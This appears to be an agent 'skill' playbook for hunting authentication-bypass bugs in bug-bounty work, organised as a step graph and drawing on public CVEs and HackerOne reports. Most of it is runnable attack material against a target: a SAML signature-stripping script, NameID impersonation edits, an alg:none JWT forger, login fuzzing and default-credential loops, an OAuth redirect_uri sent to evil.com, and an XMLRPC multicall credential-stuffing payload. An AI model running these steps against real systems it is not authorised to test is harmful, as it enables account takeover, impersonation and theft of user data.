---
name: hunt-auth-bypass
description: Hunting skill for auth bypass vulnerabilities. Built from 12 public bug bounty reports across SAML XSW / parser-differential (GitHub Enterprise CVE-2025-25291/25292), SAML signature stripping (Uber, Rocket.Chat, samlify CVE-2025-47949), SAML domain enforcement bypass via control characters (HackerOne 2024), partner-portal cross-IdP assertion reuse (Slack), WordPress XMLRPC bypassing SSO (Uber), JWT alg-confusion HS256/RS256 (Jitsi), JWT signature-validation skip (Linktree, Newspack), and token-audience confusion (Argo CD CVE-2023-22482). For standalone JWT signature/crypto forging (alg:none, key confusion, kid/jku) see hunt-jwt-crypto; this skill covers JWT only inside SSO/SAML/token-trust bypass chains. SAML assertion-layer attacks (XSW, comment injection, signature stripping, XXE-in-assertion) are owned by hunt-saml; this skill owns the broader cross-protocol auth-bypass taxonomy. Use when hunting auth bypass — see the Legacy-Protocol Matrix for branded-UI vs legacy-endpoint patterns.
sources: github, hackerone_public, github_security_lab, projectdiscovery_research
report_count: 12
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "/xmlrpc.php, /wp-login.php, /saml/, /sso/, /auth/saml/callback"
  - "/oauth/callback, /partners.*, /admin.*, /?wc-api="
  - "/api/v*/auth, /login?redirect=, /accounts/login"
  - "SAMLResponse in POST body, openid_connect or id_token in responses"
  - "Cookie domains set to .company.com (wildcard)"
  - "X-Frame-Options: SAMEORIGIN on SSO portals"
requires:
  - "target with authentication — any login surface, SSO, SAML, OAuth, API key, or session token"
skip_if:
  - "target has no authentication layer at all"
related_skills:
  hunt-idor: "auth bypass + missing object-level access = unauthenticated cross-tenant data read"
  hunt-ato: "auth-bypass primitives feed the ATO funnel (XMLRPC + credential stuffing)"
  hunt-sharepoint: "SP equivalent of WP XMLRPC pattern (/_vti_bin/Authentication.asmx)"
  hunt-saml: "SAML assertion-layer attacks (XSW, comment injection, signature stripping)"
  hunt-jwt-crypto: "standalone JWT forgery (alg:none, kid traversal, JWK injection, RS256→HS256)"
  security-arsenal: "JWT + SAML payload trees"
  triage-validation: "pre-severity gate — username enumeration alone is N/A or Info on H1"
  hunt-csrf: "Duende BFF CSRF angle on the same surface"
  hunt-subdomain: "required primitive for Duende BFF cookie-domain attack"

## CONTEXT

- SSO bypasses local auth at UI layer but NOT at API layer — XMLRPC, REST API, mobile API have own auth handlers
- SAML signature validation is often skipped or optional — library defaults may not enforce
- Partner portals and admin portals often share session cookie or JWT secret
- Plugin/module auth is independent of application auth (every WP plugin may implement its own)
- XML parser inconsistencies (SP vs IdP) enable confusion attacks (signed content differs from evaluated)
- "Authenticated-only" injection via low-privilege accounts on internal tools (Airflow pattern)
- Duende BFF: UserOrClient token-confusion lets unauthed attacker get M2M admin-scope token
- Duende BFF: cookie-domain wildcard + subdomain takeover = session-fixation ATO
- Function-level access control: if 9 sibling endpoints enforce auth, the 10th that doesn't is your bug

## GRAPH

### 1. MAP_AUTH_SURFACES
type: act
action: "Spider target for every login surface: main, admin, API, partner portal, mobile endpoints"
run: |
  # Check robots.txt, JS files, wayback for forgotten endpoints
  curl -s "https://$TARGET/robots.txt" | grep -iE "(login|admin|xmlrpc|saml|sso|auth|partner)"
  grep -rE "(SAMLResponse|samlRequest|RelayState|onelogin|shibboleth)" recon/$TARGET/*.js
  subfinder -d $TARGET | grep -E "(admin|partner|internal|sso|auth|login)"
→ 2. IDENTIFY_AUTH_MECHANISM

### 2. IDENTIFY_AUTH_MECHANISM
type: decide
action: "Determine auth mechanism per entry point"
conditions:
  - "SAML/SSO indicators (SAMLResponse, IdP redirects)" → 4. SAML_PROBE
  - "OAuth/OIDC (oauth/callback, id_token)" → 7. OAUTH_STATE_CHECK
  - "JWT-based (Authorization: Bearer eyJ...)" → 8. JWT_PROBE
  - "WordPress detected" → 3. XMLRPC_PROBE
  - "Any tech from Legacy-Protocol Matrix" → 3. LEGACY_PROTOCOL_PROBE
  - "Forms-based only" → 9. FUZZ_AUTH_PARAMS
  - "Duende BFF indicators (/bff/user, .AspNetCore.Cookies)" → 10. DUENDE_BFF_PROBE

### 3. LEGACY_PROTOCOL_PROBE
type: probe
action: "Test legacy protocol endpoints that bypass custom-branded login protections"
run: |
  # WordPress XMLRPC
  curl -s -X POST "https://$TARGET/xmlrpc.php" -H "Content-Type: text/xml" \
    -d '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>'
  # SharePoint
  curl -s -X POST "https://$TARGET/_vti_bin/Authentication.asmx" -H "Content-Type: text/xml" \
    -d '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><Mode xmlns="http://schemas.microsoft.com/sharepoint/soap/"/></soap:Body></soap:Envelope>'
  # Atlassian
  curl -s "https://$TARGET/rest/auth/1/session" -u "test:test" -w "%{http_code}"
  # Exchange
  curl -s "https://$TARGET/EWS/Exchange.asmx" -w "%{http_code}"
  # Spring Boot actuator
  curl -s "https://$TARGET/actuator/" -w "%{http_code}"
  # See Legacy-Protocol Matrix in PAYLOADS for full list per tech
note: "These endpoints frequently accept native credentials with NO rate limit, NO MFA, NO CAPTCHA. The WP XMLRPC/SP Authentication.asmx pattern is the canonical highest-impact legacy-auth bypass"
pass: "legacy endpoint reachable (200/401 not 404) and accepts native credential format" → 13. VERIFY_IMPACT
fail: "all legacy endpoints 404 or unreachable" → 4. SAML_PROBE

### 4. SAML_PROBE
type: probe
action: "Capture valid SAMLResponse, test signature stripping and XML manipulation"
run: |
  # Decode captured SAMLResponse from Burp
  echo "$SAML_B64" | base64 -d > /tmp/saml_decoded.xml
  # Strip signature entirely
  python3 -c "
  import base64, re, sys
  xml = open('/tmp/saml_decoded.xml').read()
  stripped = re.sub(r'<ds:Signature.*?</ds:Signature>', '', xml, flags=re.DOTALL)
  print(base64.b64encode(stripped.encode()).decode())
  " > /tmp/saml_stripped.b64
  # Submit stripped assertion to ACS endpoint
  curl -s -X POST "https://$TARGET/auth/saml/callback" \
    -d "SAMLResponse=$(cat /tmp/saml_stripped.b64)"
pass: "authentication succeeds with unsigned/modified assertion" → 5. SAML_IMPERSONATE
fail: "signature validation rejects modified assertion" → 6. SAML_COMMENT_INJECT

### 5. SAML_IMPERSONATE
type: extract
action: "Modify NameID to impersonate another user, re-submit"
run: |
  # Change NameID in decoded XML to victim
  sed -i 's|<NameID>[^<]*</NameID>|<NameID>admin@target.com</NameID>|' /tmp/saml_decoded.xml
  # Re-strip signature, re-encode, submit
note: "If SP doesn't validate signature at all, any user can be impersonated"
→ 13. VERIFY_IMPACT

### 6. SAML_COMMENT_INJECT
type: probe
action: "Test XML comment injection and namespace confusion for parser-differential bypass"
run: |
  # Comment injection: attacker@evil.com<!-->.victim@company.com
  # Namespace confusion: <NameID xmlns:evil="http://evil.com">victim@company.com</NameID>
  # XSW: inject sibling <Assertion> so signature-checker and business-logic reader resolve different nodes
  # Control character domain bypass: append \r or trailing space to email
note: "GitHub Enterprise CVE-2025-25291/25292: REXML vs Nokogiri resolve different elements for same XPath"
pass: "modified assertion accepted, logged in as different user" → 13. VERIFY_IMPACT
fail: "all manipulation rejected" → 7. OAUTH_STATE_CHECK

### 7. OAUTH_STATE_CHECK
type: probe
action: "Test OAuth redirect and state parameter handling"
run: |
  # Remove state parameter
  curl -s "https://$TARGET/oauth/callback?code=$AUTH_CODE" -w "%{http_code}"
  # Change redirect_uri to open redirect target
  curl -s "https://$TARGET/oauth/authorize?redirect_uri=https://evil.com&client_id=$CID"
  # Test RelayState validation in SAML
pass: "auth succeeds without state, or redirect_uri accepted to attacker domain" → 13. VERIFY_IMPACT
fail: "state/redirect validated correctly" → 8. JWT_PROBE

### 8. JWT_PROBE
type: probe
action: "Test JWT algorithm confusion and signature bypass"
run: |
  # alg:none
  python3 -c "
  import base64, json
  h = base64.b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).decode().rstrip('=')
  p = base64.b64encode(json.dumps({'user_id':1,'role':'admin'}).encode()).decode().rstrip('=')
  print(f'{h}.{p}.')
  "
  # RS256→HS256 key confusion (if public key known)
  # Audience claim bypass (token for different aud accepted)
note: "Jitsi H1 #1210502: server publishes RS256 public key, send HS256 token signed with that key. Argo CD CVE-2023-22482: aud claim not enforced"
pass: "forged/confused token accepted" → 13. VERIFY_IMPACT
fail: "JWT validation is strict" → 9. FUZZ_AUTH_PARAMS

### 9. FUZZ_AUTH_PARAMS
type: probe
action: "Fuzz authentication parameters for edge cases"
run: |
  # Null/empty password
  curl -s -X POST "https://$TARGET/login" -d "username=admin&password="
  # Array injection
  curl -s -X POST "https://$TARGET/login" -d "username=admin&password[]=array"
  # Default credentials on staging
  for cred in "admin:admin" "test:test"; do
    curl -s -X POST "https://$TARGET/login" -d "username=${cred%%:*}&password=${cred##*:}" -w "%{http_code}\n"
  done
pass: "authentication bypassed" → 13. VERIFY_IMPACT
fail: "all fuzzing rejected" → 10. DUENDE_BFF_PROBE

### 10. DUENDE_BFF_PROBE
type: probe
action: "Test Duende BFF token-confusion and session endpoints"
run: |
  # Check /bff/user claim disclosure
  curl -s "https://$TARGET/bff/user" -H "X-CSRF: 1" -H "Cookie: $SESSION_COOKIE"
  # Hit UserOrClient routes with no session — does BFF attach M2M token?
  curl -s "https://$TARGET/$ENDPOINT" -w "%{http_code}" # no cookies
  # Check if cookie domain is wildcard (.example.com)
note: "UserOrClient routes fall back to client-credentials M2M token which often has broader scope (api.admin) than any user token"
pass: "unauthed request gets proxied with M2M token, or wildcard cookie domain found" → 13. VERIFY_IMPACT
fail: "no BFF indicators" → 11. FUNCTION_LEVEL_ACCESS

### 11. FUNCTION_LEVEL_ACCESS
type: probe
action: "Test sibling admin endpoints for missing auth middleware"
run: |
  # Enumerate privileged endpoints
  for EP in "admin/users" "admin/export" "admin/delete" "admin/reset" "admin/impersonate"; do
    CODE=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/api/$EP" -H "Cookie: $SESSION_COOKIE")
    echo "/api/$EP → $CODE"
  done
  # Replay with regular-user session
  # Replay with no session
note: "If 9 endpoints under a path enforce auth middleware, the 10th that doesn't is your bug"
pass: "privileged endpoint accessible from low-priv or no session" → 13. VERIFY_IMPACT
fail: "all endpoints properly gated" → 12. CROSS_PORTAL_REUSE

### 12. CROSS_PORTAL_REUSE
type: probe
action: "Test token/cookie reuse across portals of different trust levels"
run: |
  # Get token from partner/lower-trust portal
  TOKEN=$(curl -s -X POST "https://partners.$TARGET/login" \
    -d 'email=attacker@test.com&password=pass' -c cookies.txt | grep -o 'token=[^;]*')
  # Replay against admin/higher-trust portal
  curl -s "https://admin.$TARGET/dashboard" -H "Authorization: Bearer $TOKEN"
  # Check cookie domain (.target.com wildcard bleeding between subdomains)
pass: "lower-trust token/cookie accepted at higher-trust portal" → 13. VERIFY_IMPACT
fail: "tokens scoped correctly per portal" → 14. NOT_VULNERABLE

### 13. VERIFY_IMPACT
type: probe
action: "Escalate: prove access to admin functions, other users' data, or sensitive config"
run: |
  # Don't stop at login — prove highest-privilege action achievable
  # Screenshot admin dashboard access
  # Access other users' data
  # Modify configuration
note: "Auth bypass without demonstrated impact is half a finding"
pass: "privileged action demonstrated" → 15. WRITE_FINDING
fail: "login succeeded but no escalatable impact" → 15. WRITE_FINDING

### 14. NOT_VULNERABLE
type: report
severity: none
action: "No auth bypass confirmed. Record tested vectors in brain."

### 15. WRITE_FINDING
type: report
severity: Critical
title: "Authentication Bypass — {method} on {endpoint}"
evidence:
  - "Burp request/response showing bypass"
  - "screenshot of authenticated access to privileged resource"
  - "step-by-step reproduction from fresh browser/session"
  - "for SAML: modified assertion + response"
  - "for JWT: forged token + accepted response"
  - "for legacy-protocol: curl command showing native-cred acceptance + no rate limit"
escalate:
  - "XMLRPC multicall: batch 1000 cred pairs per request → credential stuffing (hunt-ato)"
  - "SAML impersonation → workspace admin → all messages/files"
  - "Cross-portal escalation → merchant admin → customer PII + payment data"

## PAYLOADS

### legacy_protocol_matrix
context: "Legacy endpoints that bypass custom-branded login — probe these FIRST on any custom login UI"
values: |
  WordPress:    /xmlrpc.php (system.listMethods, wp.getUsersBlogs, system.multicall)
  WordPress:    /?rest_route=/wp/v2/users, /wp-json/wp/v2/users
  SharePoint:   /_vti_bin/Authentication.asmx (Mode + Login SOAP ops)
  SharePoint:   /_vti_bin/_vti_aut/author.dll, /_vti_bin/owssvr.dll
  SharePoint:   /_api/contextinfo (POST), /_api/$metadata
  Atlassian:    /rest/auth/1/session (basic-auth), /rest/api/2/myself
  Drupal:       /jsonapi/, /user/login?_format=json
  Joomla:       /administrator/index.php?option=com_login, /api/index.php/v1/users
  Exchange:     /EWS/Exchange.asmx, /Autodiscover/Autodiscover.xml, /Microsoft-Server-ActiveSync
  Citrix:       /vpn/index.html, /cgi/login, /nf/auth/doAuthentication.do
  F5 BIG-IP:    /mgmt/tm/util/bash, /tmui/login.jsp
  ASP.NET:      *.asmx?WSDL, *.svc?WSDL, trace.axd, elmah.axd
  Spring Boot:  /actuator/*, /management/*, /api/v1/swagger-ui
  Jenkins:      /jnlpJars/jenkins-cli.jar, /script, /manage
  GitLab:       /api/v3/*, /api/v4/users, /api/v4/projects
  TeamCity:     /app/rest/users, /login.html?username=&password=
  Tomcat:       /manager/html, /host-manager/html, /manager/text/list
  WebLogic:     /console/login/LoginForm.jsp, /wls-wsat/*
  Oracle EBS:   /OA_HTML/AppsLogin, /psp/*/?cmd=login

### xmlrpc_multicall
context: "Mass auth bypass via XMLRPC system.multicall — batches hundreds of cred pairs in one request"
values: |
  <methodCall><methodName>system.multicall</methodName>
  <params><param><value><array><data>
    <value><struct>
      <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
      <member><name>params</name><value><array><data>
        <value><string>admin</string></value>
        <value><string>password1</string></value>
      </data></array></value></member>
    </struct></value>
    <!-- repeat for each credential pair -->
  </data></array></value></param></params></methodCall>

### saml_attacks
context: "SAML manipulation payloads"
values: |
  Signature strip: re.sub(r'<ds:Signature.*?</ds:Signature>', '', xml, flags=re.DOTALL)
  Comment injection: attacker@evil.com<!---->.victim@company.com
  Namespace confusion: <NameID xmlns:evil="http://evil.com">victim@company.com</NameID>
  Control char domain bypass: email + \r or trailing space
  XSW: sibling <Assertion> exploiting parser-differential (REXML vs Nokogiri)

### jwt_attacks
context: "JWT bypass payloads — for full JWT crypto forging see hunt-jwt-crypto"
values: |
  alg:none — {"alg":"none","typ":"JWT"} + payload + empty signature
  RS256→HS256 — sign with server's public key as HMAC secret
  aud bypass — token for different audience (e.g. kubernetes) accepted by API

## VALIDATION

Before reporting, answer ALL three:

1. **What can the attacker DO?** Must be: authenticate as another user OR authenticate without valid credentials OR elevate to admin/privileged role. "Partial info disclosure" is not auth bypass.
2. **What does the victim LOSE?** Identify concrete asset: account takeover, all admin functions, other tenants' data, privileged API access. Abstract "security control bypass" without impact is insufficient.
3. **Can it be reproduced in 10 minutes from scratch?** Start from fresh browser, follow exact steps, arrive at authenticated access to protected resource. If reproduction requires special preconditions, document all prerequisites.

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Legacy endpoint + no rate limit | hunt-ato: credential stuff via XMLRPC multicall | ATO bypassing SSO + MFA |
| Auth bypass → admin access | hunt-idor: access all users' data with admin token | Mass data exfiltration |
| SAML impersonation → workspace admin | Direct: all messages, files, integrations | Complete workspace compromise |
| Cross-portal token reuse | Direct: merchant admin access | Customer PII + payment data |
| Duende BFF UserOrClient | Direct: M2M token with admin scope hits downstream API | Privilege escalation by design |
| Duende BFF cookie domain + subdomain takeover | hunt-subdomain: write session cookie → victim ATO | Persistent session fixation |

## REFERENCES

- GitHub Enterprise CVE-2025-25291/25292: SAML XSW via REXML vs Nokogiri parser-differential — signed node differs from consumed node (H1 #2579939)
- GitHub Enterprise CVE-2024-4985: SAML signature bypass on encrypted-assertion code branch — CVSS 10.0 (H1 #2475347)
- Uber uchat: SAML signature stripping on OneLogin SP — forged NameID accepted — $8,500 (H1 #223014)
- Uber WP: OneLogin SSO bypass via XMLRPC — shared password @@@nopass@@@ — $7,000 (H1 #138869)
- Slack SAML: confused-deputy assertion reuse — no audience-restriction/freshness check — $3,000
- HackerOne SAML: domain enforcement bypass via trailing control character in email — 2024 (H1 #2101076)
- 8x8/Jitsi: JWT RS256→HS256 alg-confusion using published public key (H1 #1210502)
- Argo CD CVE-2023-22482: JWT audience claim not validated — cross-audience token confusion — $2,400 (H1 #1889161)
- Duende CVE-2024-51987: HTTP client uses incorrect token after refresh — token-confusion family
- Authorized engagement: SharePoint /_vti_bin/Authentication.asmx — unlimited credential attempts, no rate limit, highest-impact finding
